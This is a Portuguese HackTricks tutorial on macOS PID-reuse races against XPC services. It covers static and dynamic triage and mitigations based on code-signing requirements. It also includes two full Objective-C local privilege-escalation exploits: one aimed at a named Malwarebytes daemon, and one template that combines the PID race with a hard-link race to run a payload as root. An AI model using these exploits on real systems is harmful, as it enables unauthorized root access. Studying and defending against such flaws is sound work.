# <span class="translation-source-anchor" id="macos-pid-reuse"></span>Reutilização de PID no macOS

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>Reutilização de PID

Quando um **serviço XPC** do macOS autentica um chamador resolvendo seu **PID** em vez de usar credenciais vinculadas à mensagem recebida, ele pode estar vulnerável a um ataque de reutilização de PID. O mecanismo prático não é esperar o espaço de nomes de PID dar a volta: o invasor envia uma solicitação XPC e chama imediatamente **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** com `POSIX_SPAWN_SETEXEC`, substituindo a imagem de processo do invasor por um **binário permitido, mantendo o PID**.<sup>[[1]](#references)[[2]](#references)</sup>

Se o servidor retirar a solicitação da fila e só então resolver esse PID numérico para um processo ativo para verificar assinatura de código, direitos, caminho ou processo pai, ele verá o binário substituto em vez do processo que enviou a mensagem. `POSIX_SPAWN_START_SUSPENDED` mantém o substituto confiável ativo e estável enquanto o servidor realiza a verificação.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>O que realmente está sendo disputado

A sequência vulnerável é uma **TOCTOU da identidade da mensagem**, não simplesmente “os PIDs podem se repetir”:<sup>[[1]](#references)[[2]](#references)</sup>

1. Um processo do invasor estabelece ou retoma uma conexão XPC e coloca na fila a solicitação privilegiada.
2. Antes que o serviço converta o PID da conexão em um `SecCodeRef` ou outro objeto de processo, o invasor sobrepõe o mesmo processo com um executável aprovado usando `POSIX_SPAWN_SETEXEC`.
3. O serviço valida a imagem aprovada atualmente associada a esse PID e, em seguida, despacha a solicitação controlada pelo invasor que já estava na fila.

Qualquer conversão de PID em um fluxo de dados de autorização é suspeita: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` ou `audit_token_to_pid`, seguidos de `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` ou um verificador de assinatura personalizado. Um PID usado apenas para registro não basta; confirme que ele influencia a decisão de permitir ou negar. Inspecione também os caminhos de erro: tentar primeiro uma consulta pelo token de auditoria, mas **recorrer ao PID em caso de falha** , restabelece a mesma condição de corrida. Esse padrão de fallback apareceu em uma análise de 2026 dos serviços XPC privilegiados da Intego.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Triagem estática e dinâmica rápida

Comece pelo manipulador de conexão e rastreie cada chamada que produz um PID até as verificações de assinatura de código, direitos, caminho do executável ou versão. Estes comandos permitem uma primeira análise rápida de um auxiliar em avaliação; binários sem símbolos ainda costumam expor símbolos importados, seletores Objective-C ou strings de diagnóstico:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Durante um teste controlado, defina pontos de interrupção ou hooks tanto na origem do PID quanto no verificador. Uma ocorrência de `xpc_connection_get_pid` ou `-processIdentifier` é apenas uma pista; a evidência útil é uma consulta posterior do **mesmo número inteiro** após o recebimento da solicitação. O Frida também pode aplicar hooks ao verificador específico da aplicação e ao seletor privilegiado para medir se o seletor é executado quando o invasor vence a condição de corrida de PID.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>Exemplo de exploração

Se você encontrar a função **`shouldAcceptNewConnection`** ou uma função chamada por ela **chamando** **`processIdentifier`** e não chamando **`auditToken`**. Isso provavelmente significa que ela está **verificando o PID do processo** , e não o token de auditoria.\
Como, por exemplo, nesta imagem (extraída da referência):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

Confira este exemplo de exploit (também extraído da referência) para ver as duas partes do exploit:<sup>[[1]](#references)</sup>

- Uma que **gera vários processos filhos**
- **Cada processo filho** vai **enviar** o **payload** ao serviço XPC enquanto executa **`posix_spawn`** logo após enviar a mensagem.

> [!CAUTION]
> Ao competir com `fork()` a partir de um processo Objective-C, inicie o exploit com `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` definido ou incorpore o marcador `__objc_fork_ok`:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
Primeira opção: usar **`NSTasks`** e um argumento para iniciar os processos filhos e explorar a RC

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
Este exemplo usa um **`fork`** direto para iniciar **processos filhos que explorarão a condição de corrida de PID** e, em seguida, explorar **outra condição de corrida por meio de um link físico:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Tornando a condição de corrida reproduzível

Os seguintes pontos de ajuste aparecem repetidamente em exploits funcionais de reutilização de PID e em testes recentes de auxiliares privilegiados:<sup>[[1]](#references)[[3]](#references)</sup>

- Envie a solicitação e chame `posix_spawn` imediatamente; **não** espere pela resposta. A solicitação já precisa estar na fila quando a consulta de PID do servidor ocorrer após a substituição da imagem.
- Mantenha `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED` juntos. O primeiro sinalizador preserva o PID do processo em disputa; o segundo impede que o alvo válido saia ou altere seu estado antes da validação.
- Use vários processos concorrentes de curta duração e repita toda a sequência de conexão/solicitação/execução. A quantidade ideal depende do alvo; processos filhos em excesso podem deixar o serviço mais lento e piorar a janela de oportunidade.
- A substituição precisa satisfazer o requisito **completo** do servidor. Reutilize o binário do cliente legítimo quando possível e confira primeiro o requisito designado com `codesign -d -r- "/path/to/client.app"`.
- Primeiro, invoque um seletor exportado inofensivo ou um método somente de leitura. Isso permite distinguir a autenticação bem-sucedida da exploração bem-sucedida de uma primitiva privilegiada posterior.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>Evitando a ponte de PID

No macOS 13 e versões posteriores, o Foundation disponibiliza `-[NSXPCConnection setCodeSigningRequirement:]`. Defina o requisito do par exatamente uma vez e **antes** de `resume`; strings de requisito malformadas geram uma exceção (ou um erro fatal no Swift), e uma mensagem de um par que não satisfaça o requisito invalida a conexão. Isso permite que o XPC imponha a identidade de código do par sem que o código do aplicativo precise resolver um PID.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

Na API moderna de baixo nível para listener, no macOS 26 e versões posteriores, `xpc_listener_set_peer_requirement` aplica um `xpc_peer_requirement_t` validado enquanto o listener está inativo. O XPC descarta as solicitações que não atendem a esse requisito; as sessões de pares criadas pelo listener **não** o herdam. Portanto, aplique também um requisito de sessão apropriado quando essas sessões autorizarem operações privilegiadas.<sup>[[7]](#references)</sup>

> [!WARNING]
> Não tente “corrigir” isso copiando um token de auditoria e depois convertendo-o de volta em PID para a consulta real de `SecCode`. Mantenha a identidade derivada do token de auditoria durante toda a decisão de autorização ou use uma API de requisito de par XPC de ponta a ponta.<sup>[[2]](#references)[[6]](#references)</sup> As APIs de token de auditoria aplicadas a toda a conexão também apresentam uma classe de condição de corrida distinta, abordada em [Ataque a macOS xpc_connection_get_audit_token](macos-xpc_connection_get_audit_token-attack.md).

## <span class="translation-source-anchor" id="other-examples"></span>Outros exemplos

- [**Intego X9: por que seu antivírus para macOS não deve confiar em PIDs**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - Escalada de privilégios local contra um auxiliar privilegiado de antivírus que autenticava clientes por PID.<sup>[[3]](#references)</sup>
- [**Explorando o serviço XPC do GOG Galaxy para escalada de privilégios no macOS**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe Reborn (Parte II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Aprenda a explorar XPC - Parte 2: diga não ao PID!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [Não confie no PID! Histórias de um simples erro lógico e onde encontrá-lo - Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: por que seu antivírus para macOS não deve confiar em PIDs](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [Explorando o serviço XPC do GOG Galaxy para escalada de privilégios no macOS](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe Reborn (Parte II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Developer — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Developer — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
